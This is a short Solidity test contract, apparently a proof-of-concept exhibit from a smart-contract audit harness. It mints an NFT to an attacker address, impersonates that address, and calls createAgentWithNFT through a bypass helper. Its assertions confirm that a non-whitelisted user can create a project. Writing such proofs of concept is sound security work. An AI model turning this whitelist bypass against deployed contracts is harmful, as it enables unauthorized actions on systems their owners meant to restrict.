// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 123;
        nft.mint(attacker, tokenId);

        bytes32 pid = bytes32("L09_project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "https://example.com",
            tokenId
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "project not created");
    }
}
